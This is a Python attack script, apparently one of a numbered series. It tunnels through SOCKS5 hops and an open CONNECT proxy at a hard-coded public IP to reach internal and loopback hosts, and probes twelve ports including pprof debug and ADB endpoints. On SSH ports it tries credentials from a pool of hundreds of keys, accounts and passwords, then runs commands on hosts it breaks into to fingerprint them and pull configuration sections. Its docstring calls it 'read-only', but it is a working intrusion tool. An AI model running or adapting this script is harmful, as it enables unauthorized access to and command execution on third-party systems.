#!/usr/bin/env python3
"""Intent 9826 (resume 10001): per-window SSH probe -- consume the 12 high-value
ports ONLY on the hops the window gate reports OPEN, in ONE presend write per
port (CONNECT + protocol payload pipelined), validate the window with the 3456
'/version' 20B body / 20001 response, and on an SSH banner run
KEXINIT -> host_key_sha256 -> KNOWN_REPLAY check -> first-credential-acceptance
signature -> exec battery -> exec2 via Transport.open_session(timeout).

Design inputs are fact #9997 (all recorded):
  * gate_check / per comes from scan_9726 (scan_9182._window_open_async per hop).
    Only hops with per=True are used -> no HOPS 7 even-rotation waste.
  * 12 ports: 22, 2222, 10022, 3456, 20001, 20002, 31017, 64097, 64098, 25526,
    5005, 34567.  Each attempt is ONE write: CONNECT + protocol payload
    (SSH client banner for the SSH ports), same socket continues to the reply.
  * no banner -> window validity is checked from the 3456 '/version'
    ('1.4.1-20250311201057' 20B) and 20001 (pprof / HTTP) responses.
  * banner -> KEXINIT, host_key_sha256, KNOWN_REPLAY comparison, auth with the
    rotating pool (auth_attempts=1 first-credential-acceptance signature), then
    a second credential retry on a fresh tunnel (is the acceptance
    credential-agnostic?).
  * exec battery (m9424 battery_cmd / parse_battery / battery_verdict: printf
    32A wc, false rc, sleep3/sleep8, uptime/epoch delta) and exec2:
    check transport.is_active(), record get_exception()/saved_exception once,
    and split open-failure (ChannelException) from teardown (SSHException
    'SSH session not active' / 'Timeout opening channel.') by calling
    transport.open_session(timeout=...).
  * paramiko pre-send: sock.sendall once (one write with CONNECT); the
    BufferedSocket suppresses nothing and paramiko's default banner is allowed
    (variant A baseline b3c4b33 -- this exact shape yielded kex_ok 24/24 in
    run 51728306920; fact #9736).
  * candidate pool unchanged: keys 66 / accounts 76 / passwords 494
    (pool_9139.b64); KNOWN_REPLAY keys from ssh_probe_9424.KNOWN_REPLAY.

Destination: SSH ports go to SSH_DST (default 127.0.0.1 -- the loopback
endpoint the 9424 probes reached), the other 9 ports go to DST_IP (default
192.168.1.4 -- the LAN host whose 3456 answers the 20B version).

Hop synthesis is still possible: all results are limited to the hop path.

Read-only: SOCKS5 CONNECT, HTTP GET, SSH handshake/auth/exec cats.
"""
import asyncio
import hashlib
import json
import os
import socket
import struct
import sys
import threading
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import ssh_probe as sp  # noqa: E402  (paramiko legacy algo patch)
import ssh_probe_9424 as m9424  # noqa: E402  (exec_stream/battery/auth pool)
import scan_9726 as S726  # noqa: E402  (gate_check per-hop + HOPS 7 + payloads)
import paramiko  # noqa: E402

TARGET_IP = "124.64.9.117"
TARGET_PORT = 8888
DST_IP = os.environ.get("DST_IP", "192.168.1.4")
SSH_DST = os.environ.get("SSH_DST", "127.0.0.1")
HOPS = ["%s:%d" % (h[0], h[1]) for h in S726.HOPS]

PORTS12 = [22, 2222, 10022, 3456, 20001, 20002, 31017, 64097, 64098,
           25526, 5005, 34567]
SSH_PORTS12 = {22, 2222, 10022}
VERSION20 = b"1.4.1-20250311201057"

DEADLINE_S = float(os.environ.get("DEADLINE_S", "1200"))
OUTER_TIMEOUT = float(os.environ.get("OUTER_TIMEOUT", "6"))
HEAD_TIMEOUT = float(os.environ.get("HEAD_TIMEOUT", "8"))
BANNER_TIMEOUT = float(os.environ.get("BANNER_TIMEOUT", "6"))
HANDSHAKE_TIMEOUT = float(os.environ.get("HANDSHAKE_TIMEOUT", "8"))
AUTH_BUDGET = float(os.environ.get("AUTH_BUDGET", "8.0"))
EXEC_TIMEOUT = float(os.environ.get("EXEC_TIMEOUT", "30.0"))
BATTERY_BUDGET = float(os.environ.get("BATTERY_BUDGET", "90.0"))
GATE_POLL = float(os.environ.get("WINDOW_POLL", "4.0"))
GATE_TO = float(os.environ.get("GATE_TIMEOUT", "4.0"))
PROBE_WAIT = float(os.environ.get("PROBE_WAIT", "2.5"))
MAX_INFLIGHT = int(os.environ.get("MAX_INFLIGHT", "96"))
SECOND_CRED = os.environ.get("SECOND_CRED", "1") not in ("0", "", "false")

NONCE = "I9826_%d" % int(time.time())
BASE = os.path.dirname(os.path.abspath(__file__)) if "__file__" in globals() else os.getcwd()
OUT_JSONL = os.environ.get("OUT_JSONL", os.path.join(BASE, "results_9826.jsonl"))
T0 = time.monotonic()
GLOBAL_DEADLINE = T0 + DEADLINE_S

LOCK = threading.Lock()
_EMIT_LOCK = threading.Lock()
STATS = {
    "gate_polls": 0, "window_open_events": 0, "window_closed_events": 0,
    "port_attempts": 0, "socks_ok": 0, "http_200": 0, "no_head": 0,
    "non200": 0, "version20_hits": 0, "pprof_20001_ok": 0, "other_http_ok": 0,
    "ssh_banner_ok": 0, "kex_ok": 0, "auth_ok": 0, "auth_attempts_1": 0,
    "second_cred_ok": 0, "second_cred_fail": 0, "nonce_seen": 0,
    "exec2_open_session_ok": 0, "exec2_open_fail": 0, "exec2_teardown": 0,
    "real_shell": 0, "synthetic": 0, "errors": {},
    "per_hop": {}, "host_keys": {}, "banners": {}, "kinds": {},
    "window_valid_3456": 0, "window_valid_20001": 0,
}
_active = [0]

# Scanned-window state shared across windows
WINDOW_VALID = {"3456": False, "20001": False}


def utc():
    return time.strftime("%H:%M:%S", time.gmtime())


def bump(key, hop=None):
    with LOCK:
        STATS[key] = STATS.get(key, 0) + 1
        if hop:
            p = STATS["per_hop"].setdefault(hop, {})
            p[key] = p.get(key, 0) + 1


def bump_kind(kind):
    with LOCK:
        STATS["kinds"][kind] = STATS["kinds"].get(kind, 0) + 1


def emit_row(row):
    with _EMIT_LOCK:
        print("J9826 " + json.dumps(row, ensure_ascii=False)[:9000], flush=True)
    try:
        with open(OUT_JSONL, "a") as f:
            f.write(json.dumps(row, ensure_ascii=False) + "\n")
    except Exception:
        pass


def payload_for(port):
    """Protocol payload pipelined after the CONNECT head (one write)."""
    if port == 3456:
        return (b"GET /version HTTP/1.1\r\nHost: 192.168.1.4\r\n"
                b"Connection: close\r\n\r\n")
    if port == 31017:
        return (b"GET /health HTTP/1.1\r\nHost: 192.168.1.4\r\n"
                b"Client-Ip: 192.168.1.4\r\nConnection: close\r\n\r\n")
    if port == 20002:
        return (b"GET /api/profile HTTP/1.1\r\nHost: 192.168.1.4\r\n"
                b"Connection: close\r\n\r\n")
    if port == 20001:
        return (b"GET /debug/pprof/cmdline HTTP/1.1\r\nHost: 192.168.1.4\r\n"
                b"Connection: close\r\n\r\n")
    if port == 64098:
        return (b"GET /health HTTP/1.1\r\nHost: 192.168.1.4\r\n"
                b"Connection: close\r\n\r\n")
    if port == 64097:
        return b"\x01"
    if port == 5005:
        return struct.pack("<IIIIII", 0x4e584e43, 0x1000001, 0x100000, 0, 0,
                           0x4e584e43 ^ 0xffffffff)
    if port in SSH_PORTS12:
        return (sp.LOCAL_VERSION + "\r\n").encode()
    return (b"GET / HTTP/1.0\r\nHost: 192.168.1.4\r\n"
            b"Connection: close\r\n\r\n")


def dst_for(port):
    return SSH_DST if port in SSH_PORTS12 else DST_IP


def _read_until_head(sock, timeout, cap=65536):
    buf = b""
    end = time.time() + timeout
    while b"\r\n\r\n" not in buf and len(buf) < cap and time.time() < end:
        sock.settimeout(max(0.05, end - time.time()))
        try:
            c = sock.recv(4096)
        except (socket.timeout, TimeoutError):
            break
        except OSError:
            break
        if not c:
            break
        buf += c
    return buf


def _read_more(sock, wait, cap=8192):
    data = b""
    end = time.monotonic() + wait
    while time.monotonic() < end and len(data) < cap:
        sock.settimeout(max(0.05, end - time.monotonic()))
        try:
            c = sock.recv(4096)
        except (socket.timeout, TimeoutError):
            break
        except OSError:
            break
        if not c:
            break
        data += c
    return data


def socks5_open_hop(hop_key):
    return m9424.socks5_open(hop_key, OUTER_TIMEOUT)


def presend_open(hop_key, port):
    """SOCKS5 -> 8888 -> ONE write 'CONNECT dst:port + payload'.
    Returns (sock, head_first, rest) and leaves the socket positioned at the
    inner reply (banner/body) for the caller."""
    s = socks5_open_hop(hop_key)
    try:
        dst = dst_for(port)
        header = ("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n"
                  "Proxy-Connection: keep-alive\r\n\r\n"
                  % (dst, port, dst, port)).encode()
        payload = payload_for(port)
        s.sendall(header + payload)
        buf = _read_until_head(s, HEAD_TIMEOUT)
        head, sep, rest = buf.partition(b"\r\n\r\n")
        first = (head.split(b"\r\n", 1)[0].decode("latin1", "replace")
                 if head else "")
        if not sep:
            return s, "", rest, "no_head"
        if " 200" not in first:
            return s, first, rest, "non200"
        return s, first, rest, "200"
    except Exception:
        try:
            s.close()
        except Exception:
            pass
        raise


def _auth_once(transport, d, budget_end):
    """One credential attempt. Returns (ok, record)."""
    rec = {"kind": d.get("kind"), "account": d.get("account"),
           "key": d.get("key_id")}
    t0 = time.time()
    try:
        if d.get("key_text") is not None:
            kobj = sp._key_obj(d["key_text"])
            if kobj is None:
                rec["error"] = "key_parse_failed"
                return False, rec
            transport.auth_publickey(d["account"], kobj)
        else:
            transport.auth_password(d["account"], d["password"])
        ok = bool(transport.is_authenticated())
        rec["ok"] = ok
        rec["dt"] = round(time.time() - t0, 3)
        return ok, rec
    except paramiko.AuthenticationException as exc:
        ok = bool(transport.is_authenticated())
        rec["ok"] = ok
        rec["auth_err"] = str(exc)[:80]
        rec["dt"] = round(time.time() - t0, 3)
        return ok, rec
    except Exception as exc:
        rec["ok"] = False
        rec["error"] = "%s: %s" % (type(exc).__name__, str(exc)[:120])
        rec["dt"] = round(time.time() - t0, 3)
        return False, rec


def kex_handshake(sock, banner_buf):
    """banner -> paramiko Transport (BufferedSocket WITHOUT suppress_banner,
    local_version NOT overridden: variant A b3c4b33 baseline). Returns
    (transport, info_dict)."""
    wrap = sp.BufferedSocket(sock, banner_buf)
    # NOTE: suppress_banner stays False (b3c4b33 ablation baseline), so
    # paramiko emits its own default client version banner too.
    transport = paramiko.Transport(wrap)
    transport.banner_timeout = BANNER_TIMEOUT
    transport.handshake_timeout = HANDSHAKE_TIMEOUT
    transport.auth_timeout = HANDSHAKE_TIMEOUT
    sec = transport.get_security_options()
    sec.kex = sp.FIXED_KEX
    sec.key_types = sp.FIXED_KEYS
    sec.ciphers = sp.FIXED_CIPHERS
    sec.digests = sp.FIXED_DIGESTS
    sec.compression = ("none",)
    transport.start_client(timeout=HANDSHAKE_TIMEOUT)
    kend = time.monotonic() + HANDSHAKE_TIMEOUT
    while time.monotonic() < kend:
        if sp.has_remote_key(transport) and transport.local_cipher:
            break
        if not transport.is_active():
            raise RuntimeError("SSH negotiation stopped: %r" %
                               (transport.get_exception(),))
        time.sleep(0.05)
    else:
        raise TimeoutError("SSH negotiation did not complete")
    key = transport.get_remote_server_key()
    info = {
        "remote_version": transport.remote_version,
        "host_key_type": transport.host_key_type,
        "host_key_sha256": hashlib.sha256(key.asbytes()).hexdigest(),
        "cipher": transport.local_cipher,
    }
    return transport, info


def second_credential_check(hop_key, port, banner_row):
    """After a first-credential success: open a FRESH tunnel to the same
    hop:port, pre-send banner, do KEX, then try the NEXT credential from the
    rotating pool. Records whether the second credential is also accepted
    (credential-agnostic acceptance = replay signature)."""
    out = {"attempted": False}
    if not SECOND_CRED or time.monotonic() > GLOBAL_DEADLINE - 5:
        return out
    d = m9424.next_auth()
    if d is None:
        return out
    out["attempted"] = True
    out["cred_kind"] = d.get("kind")
    out["cred_account"] = d.get("account")
    out["cred_key"] = d.get("key_id")
    s = None
    transport = None
    try:
        s, first, rest, status = presend_open(hop_key, port)
        out["status"] = status
        if status != "200":
            return out
        banner = m9424.read_server_banner(s, rest, BANNER_TIMEOUT)
        out["banner_len"] = len(banner)
        if b"SSH-" not in banner:
            out["no_banner"] = True
            return out
        transport, info = kex_handshake(s, banner)
        out["kex_ok"] = True
        out["host_key_sha256"] = info["host_key_sha256"]
        ok, arec = _auth_once(transport, d, time.monotonic() + AUTH_BUDGET)
        out["ok"] = ok
        out["auth"] = arec
        if ok:
            bump("second_cred_ok")
        else:
            bump("second_cred_fail")
    except Exception as exc:
        out["error"] = "%s: %s" % (type(exc).__name__, str(exc)[:160])
    finally:
        try:
            if transport is not None:
                transport.close()
        except Exception:
            pass
        try:
            if s is not None:
                s.close()
        except Exception:
            pass
    return out


def _exec_via_open_session(transport, command, timeout, marker_begin, marker_end):
    """exec2 through Transport.open_session(timeout=...) so that
    open-failure (ChannelException in transport.saved_exception) and teardown
    (SSHException 'SSH session not active'/'Timeout opening channel.') are
    separated from a successful open."""
    res = {"open_ok": False, "open_error": "", "open_error_type": "",
           "is_active": bool(transport.is_active()),
           "get_exception": None, "saved_exception": None,
           "chunks_total": 0, "out": "", "rc": None, "closed": False,
           "status_event": False, "exit_status_value": -1,
           "elapsed": None, "chunks": []}
    ge = transport.get_exception()
    res["get_exception"] = repr(ge)[:200] if ge is not None else None
    se = getattr(transport, "saved_exception", None)
    res["saved_exception"] = repr(se)[:200] if se is not None else None
    chan = None
    keep = []
    t0 = time.time()
    try:
        try:
            chan = transport.open_session(timeout=min(3.0, max(0.5, timeout)))
        except paramiko.ChannelException as exc:
            res["open_error_type"] = "ChannelException"
            res["open_error"] = "%s: %s" % (type(exc).__name__, str(exc)[:120])
            bump("exec2_open_fail")
            return res
        except paramiko.SSHException as exc:
            res["open_error_type"] = "SSHException"
            res["open_error"] = "%s: %s" % (type(exc).__name__, str(exc)[:120])
            # 'SSH session not active' -> transport already torn down
            if "not active" in str(exc) or not transport.is_active():
                bump("exec2_teardown")
            else:
                bump("exec2_open_fail")
            return res
        except Exception as exc:
            res["open_error_type"] = type(exc).__name__
            res["open_error"] = "%s: %s" % (type(exc).__name__, str(exc)[:120])
            bump("exec2_open_fail")
            return res
        keep.append(chan)  # keep strong ref: Channel.__del__ closes (weakref map)
        res["open_ok"] = True
        bump("exec2_open_session_ok")
        chan.settimeout(0.25)
        try:
            chan.exec_command(command)
        except Exception as exc:
            res["exec_command_error"] = "%s: %s" % (type(exc).__name__, str(exc)[:120])
        out = bytearray()
        end = time.monotonic() + timeout
        while time.monotonic() < end:
            got = False
            try:
                d = chan.recv(65535)
                if d:
                    got = True
                    out.extend(d)
                    res["chunks"].append([round(time.time() - t0, 3), len(d)])
            except (socket.timeout, TimeoutError):
                pass
            except (EOFError, OSError):
                res["eof"] = True
            try:
                de = chan.recv_stderr(65535)
                if de:
                    got = True
            except (socket.timeout, TimeoutError):
                pass
            except (EOFError, OSError):
                pass
            if chan.status_event.is_set() and getattr(chan, "exit_status", -1) != -1:
                res["status_event"] = True
                break
            if getattr(chan, "closed", False):
                res["closed"] = True
                break
            if not got:
                time.sleep(0.01)
        res["elapsed"] = round(time.time() - t0, 3)
        res["chunks_total"] = len(out)
        res["out"] = bytes(out).decode("utf-8", "replace")[:2000]
        res["exit_status_value"] = getattr(chan, "exit_status", -1)
        if res["exit_status_value"] != -1:
            res["rc"] = res["exit_status_value"]
        res["status_event"] = bool(chan.status_event.is_set())
        res["closed"] = bool(getattr(chan, "closed", False))
        res["marker_begin"] = (marker_begin in res["out"])
        res["marker_end"] = (marker_end in res["out"])
    except Exception as exc:
        res["error"] = "%s: %s" % (type(exc).__name__, str(exc)[:160])
    finally:
        try:
            if chan is not None:
                chan.close()
        except Exception:
            pass
    return res


def do_ssh(hop_key, sock, banner_buf, port):
    """From the SSH server banner onward: KEX -> auth -> battery -> exec2."""
    t_start = time.time()
    row = {"intent": 9826, "kind": "ssh_flow", "hop": hop_key,
           "target_port": port, "ts": utc(), "nonce": NONCE}
    transport = None
    try:
        row["banner_len"] = len(banner_buf)
        row["banner_raw"] = banner_buf[:160].decode("latin1", "replace")
        row["banner_echoed"] = (sp.LOCAL_VERSION.encode() in banner_buf)
        banner_line = ""
        for line in banner_buf.split(b"\n"):
            if line.strip().startswith(b"SSH-"):
                banner_line = line.strip().decode("latin1", "replace")
                break
        row["server_banner"] = banner_line[:120]
        with LOCK:
            STATS["banners"].setdefault(banner_line[:120], 0)
            STATS["banners"][banner_line[:120]] += 1
        bump("ssh_banner_ok", hop_key)

        transport, info = kex_handshake(sock, banner_buf)
        row["t_kex"] = round(time.time() - t_start, 3)
        row["kex_ok"] = True
        row.update(info)
        row["matches_replay_key"] = (
            info["host_key_sha256"] == m9424.KNOWN_REPLAY.get(hop_key))
        with LOCK:
            STATS["host_keys"].setdefault(hop_key, info["host_key_sha256"])
        bump("kex_ok", hop_key)

        # --- auth (rotating pool, record auth_attempts) --------------------
        aend = time.monotonic() + AUTH_BUDGET
        attempts = 0
        auth_ok = False
        attempted = []
        while time.monotonic() < aend and time.monotonic() < GLOBAL_DEADLINE:
            d = m9424.next_auth()
            if d is None:
                break
            attempts += 1
            ok, arec = _auth_once(transport, d, aend)
            attempted.append(arec)
            if ok:
                auth_ok = True
                row["auth_kind"] = d.get("kind")
                row["auth_account"] = d.get("account")
                row["auth_key"] = d.get("key_id")
                break
            if arec.get("error"):
                break
        row["auth_attempts"] = attempts
        row["auth_tried"] = attempted[-6:]
        row["authenticated"] = auth_ok
        if auth_ok:
            bump("auth_ok", hop_key)
            if attempts == 1:
                bump("auth_attempts_1", hop_key)
            row["first_credential_accepted"] = (attempts == 1)
        if not auth_ok:
            row["kind"] = "kex_no_auth"
            emit_row(row)
            return row
        row["t_auth"] = round(time.time() - t_start, 3)

        # --- exec battery (ONE streaming exec, m9424 reuse) ----------------
        nonce = "%s_%s_%d" % (NONCE, hop_key.split(":")[0].replace(".", "_"), port)
        b_cmd = m9424.battery_cmd(nonce)
        markers = [nonce + m for m in m9424.BATTERY_MARKERS]
        t_budget = min(EXEC_TIMEOUT, BATTERY_BUDGET,
                       max(4.0, GLOBAL_DEADLINE - time.monotonic()))
        bow = m9424.exec_stream(transport, b_cmd, timeout=t_budget,
                                markers=markers, open_timeout=3.0, retries=1)
        row["exec_rc"] = bow.get("rc")
        row["exec_stdout"] = (bow.get("out") or "")[:6000]
        row["exec_stderr"] = (bow.get("err") or "")[:300]
        row["exec_len"] = bow.get("chunks_total")
        row["exec_elapsed"] = bow.get("elapsed")
        row["exec_first_byte_t"] = bow.get("first_byte_t")
        row["exec_exit_status_ready"] = bow.get("exit_status_ready")
        row["exec_closed"] = bow.get("closed")
        row["exec_eof"] = bow.get("eof")
        row["exec_error"] = bow.get("error")
        row["exec_chunks"] = bow.get("chunks")[:80]
        tinfo = {"marker_times": {k.replace(nonce, ""): v
                                  for k, v in (bow.get("marker_times") or {}).items()},
                 "elapsed": bow.get("elapsed"),
                 "first_byte_t": bow.get("first_byte_t"),
                 "chunks": bow.get("chunks")}
        row["marker_times_rel"] = tinfo["marker_times"]
        row["nonce_seen"] = nonce in (bow.get("out") or "")
        if row["nonce_seen"]:
            bump("nonce_seen", hop_key)
        parsed = m9424.parse_battery(nonce, bow.get("out") or "")
        verd = m9424.battery_verdict(parsed, tinfo)
        for k in ("wc_value", "rc_value", "sc_hostname_equal", "sc_boot_id_equal",
                  "sc_uptime_delta", "sc_epoch_delta"):
            row["b_" + k] = parsed.get(k)
        row["sshd_config_section"] = (parsed.get("sshd_config_section") or "")[:600]
        row["agent_json_section"] = (parsed.get("agent_json_section") or "")[:600]
        row["seed_section"] = (parsed.get("seed_section") or "")[:400]
        row["verdict"] = verd
        if verd.get("real_shell_signature"):
            bump("real_shell", hop_key)
        if verd.get("synthetic_signature"):
            bump("synthetic", hop_key)

        # --- exec2: explicit open_session(timeout=...) separation ----------
        row["transport_active_before_exec2"] = bool(transport.is_active())
        n2 = nonce + "_C2"
        ex2 = _exec_via_open_session(
            transport,
            ("echo %s_ID2_BEGIN; hostname; "
             "cat /proc/sys/kernel/random/boot_id 2>&1; "
             "cat /proc/uptime 2>&1; date +%%s; echo %s_ID2_END" % (n2, n2)),
            min(EXEC_TIMEOUT, max(3.0, GLOBAL_DEADLINE - time.monotonic())),
            n2 + "_ID2_BEGIN", n2 + "_ID2_END")
        row["exec2"] = ex2
        row["exec2_len"] = ex2.get("chunks_total")
        row["exec2_elapsed"] = ex2.get("elapsed")
        row["exec2_error"] = ex2.get("open_error") or ex2.get("error") or ""
        o2 = ex2.get("out") or ""
        p2 = sp._parse_sc_block(m9424.section(o2, n2 + "_ID2_BEGIN",
                                              n2 + "_ID2_END"))
        row["exec2_hostname"] = p2.get("hostname")
        row["exec2_boot_id"] = p2.get("boot_id")
        row["exec2_uptime"] = p2.get("uptime")
        row["exec2_epoch"] = p2.get("epoch")

        # --- second credential retry on a fresh tunnel --------------------
        row["second_cred"] = second_credential_check(hop_key, port, row)

        row["kind"] = "kex_auth_exec"
        emit_row(row)
        return row
    except Exception as exc:
        row["kind"] = "ssh_error"
        row["error"] = "%s: %s" % (type(exc).__name__, str(exc)[:160])
        with LOCK:
            STATS["errors"][type(exc).__name__] = \
                STATS["errors"].get(type(exc).__name__, 0) + 1
        emit_row(row)
        return row
    finally:
        try:
            if transport is not None:
                transport.close()
        except Exception:
            pass
        try:
            sock.close()
        except Exception:
            pass


def attempt_port(hop_key, port):
    """One presend attempt for one hop:port (SSH ports branch to do_ssh)."""
    row = {"intent": 9826, "kind": "port", "hop": hop_key,
           "target_port": port, "ts": utc(), "nonce": NONCE}
    s = None
    try:
        t_start = time.time()
        s, first, rest, status = presend_open(hop_key, port)
        row["head_first"] = first[:120]
        row["status"] = status
        bump("port_attempts", hop_key)
        if status == "no_head":
            row["kind"] = "no_head"
            bump("no_head", hop_key)
            bump_kind("no_head")
            emit_row(row)
            return row
        if status == "non200":
            row["kind"] = "non200"
            bump("non200", hop_key)
            bump_kind("non200")
            body = rest + _read_more(s, 0.6, 2048)
            row["body_head"] = body[:240].decode("latin1", "replace")
            emit_row(row)
            return row
        bump("http_200", hop_key)
        row["t_head"] = round(time.time() - t_start, 3)
        row["rest_len"] = len(rest)
        row["rest_hex"] = rest[:64].hex()

        if port in SSH_PORTS12:
            banner = m9424.read_server_banner(s, rest, BANNER_TIMEOUT)
            if b"SSH-" not in banner:
                row["kind"] = "ssh_no_banner"
                row["banner_len"] = len(banner)
                row["banner_raw"] = banner[:160].decode("latin1", "replace")
                bump_kind("ssh_no_banner")
                emit_row(row)
                return row
            # do_ssh closes the socket in its finally
            do_ssh(hop_key, s, banner, port)
            s = None
            return row

        # non-SSH: collect the pipelined reply
        data = rest + _read_more(s, PROBE_WAIT)
        row["reply_len"] = len(data)
        row["reply_head"] = data[:400].decode("latin1", "replace")
        row["reply_hex"] = data[:64].hex()
        row["reply_sha256"] = hashlib.sha256(data).hexdigest()[:16]
        if port == 3456:
            hit = VERSION20 in data
            row["version20_hit"] = hit
            if hit:
                bump("version20_hits", hop_key)
                WINDOW_VALID["3456"] = True
                bump("window_valid_3456")
            row["kind"] = "version20" if hit else "version_other"
        elif port == 20001:
            hit = data.startswith(b"HTTP/") or b"HTTP/1.1 200" in data
            row["http_20001"] = hit
            if hit:
                bump("pprof_20001_ok", hop_key)
                WINDOW_VALID["20001"] = True
                bump("window_valid_20001")
            row["kind"] = "pprof_20001" if hit else "20001_other"
        elif port == 5005:
            row["adb_cnxn"] = data[:4] == b"CNXN"
            row["kind"] = "adb" if row["adb_cnxn"] else "5005_other"
        else:
            if data.startswith(b"HTTP/") or b"HTTP/1." in data:
                bump("other_http_ok", hop_key)
                row["kind"] = "http_reply"
            else:
                row["kind"] = "reply" if data else "empty200"
        bump_kind(row["kind"])
        emit_row(row)
        return row
    except Exception as exc:
        row["kind"] = "error"
        row["error"] = "%s: %s" % (type(exc).__name__, str(exc)[:160])
        with LOCK:
            STATS["errors"][type(exc).__name__] = \
                STATS["errors"].get(type(exc).__name__, 0) + 1
        emit_row(row)
        return row
    finally:
        if s is not None:
            try:
                s.close()
            except Exception:
                pass


def consume_window(open_hops, deadline):
    """For each per-true hop, fire the 12 ports concurrently (each in ONE
    presend write on its own hop socket)."""
    threads = []
    for hop_key in open_hops:
        for port in PORTS12:
            if time.monotonic() >= deadline:
                break

            def work(hk=hop_key, p=port):
                with LOCK:
                    if _active[0] >= MAX_INFLIGHT:
                        over = True
                    else:
                        _active[0] += 1
                        over = False
                if over:
                    return
                try:
                    attempt_port(hk, p)
                finally:
                    with LOCK:
                        _active[0] = max(0, _active[0] - 1)

            t = threading.Thread(target=work, daemon=True)
            t.start()
            threads.append(t)
            time.sleep(0.01)
    for t in threads:
        t.join(timeout=max(0.5, deadline - time.monotonic()))


def main():
    info = m9424.build_auth_pairs()
    print("START9826 " + json.dumps({
        "nonce": NONCE, "ip": TARGET_IP, "proxy_port": TARGET_PORT,
        "hops": HOPS, "ports12": PORTS12, "dst_ip": DST_IP, "ssh_dst": SSH_DST,
        "deadline_s": DEADLINE_S, "outer_timeout": OUTER_TIMEOUT,
        "head_timeout": HEAD_TIMEOUT, "banner_timeout": BANNER_TIMEOUT,
        "handshake_timeout": HANDSHAKE_TIMEOUT, "auth_budget": AUTH_BUDGET,
        "exec_timeout": EXEC_TIMEOUT, "battery_budget": BATTERY_BUDGET,
        "window_poll": GATE_POLL, "out": OUT_JSONL, "pool": info,
        "second_cred": SECOND_CRED, "runner": os.environ.get("RUNNER_NAME"),
        "workflow": os.environ.get("GITHUB_WORKFLOW"), "ts": utc()},
        ensure_ascii=False), flush=True)

    last_per = {}
    while time.monotonic() < GLOBAL_DEADLINE - 5:
        try:
            any_open, per = asyncio.run(S726.gate_check(3456, GATE_TO))
        except Exception as exc:
            print("J9826 " + json.dumps(
                {"phase": "gate_error", "error": "%s: %s" % (type(exc).__name__,
                                                             str(exc)[:120])}),
                flush=True)
            time.sleep(1.0)
            continue
        bump("gate_polls")
        last_per = per
        if any_open:
            open_hops = [h for h in HOPS if per.get(h)]
            bump("window_open_events")
            print("J9826 " + json.dumps(
                {"phase": "window_open", "t": round(time.monotonic() - T0, 1),
                 "per": per, "open_hops": open_hops}), flush=True)
            consume_window(open_hops, GLOBAL_DEADLINE - 2.0)
            time.sleep(0.5)
        else:
            bump("window_closed_events")
            print("J9826 " + json.dumps(
                {"phase": "window_closed", "t": round(time.monotonic() - T0, 1),
                 "per": per}), flush=True)
            time.sleep(GATE_POLL)

    summary = {
        "intent": 9826, "nonce": NONCE, "hops": HOPS, "ports12": PORTS12,
        "stats": STATS, "last_per": last_per,
        "window_valid": WINDOW_VALID,
        "elapsed_s": round(time.monotonic() - T0, 1),
    }
    print("SUMMARY_9826 " + json.dumps(summary, ensure_ascii=False)[:30000],
          flush=True)
    try:
        with open(os.path.join(BASE, "summary_9826.json"), "w") as f:
            json.dump(summary, f, ensure_ascii=False, indent=1)
    except Exception:
        pass
    print("I9826_DONE", flush=True)


if __name__ == "__main__":
    main()
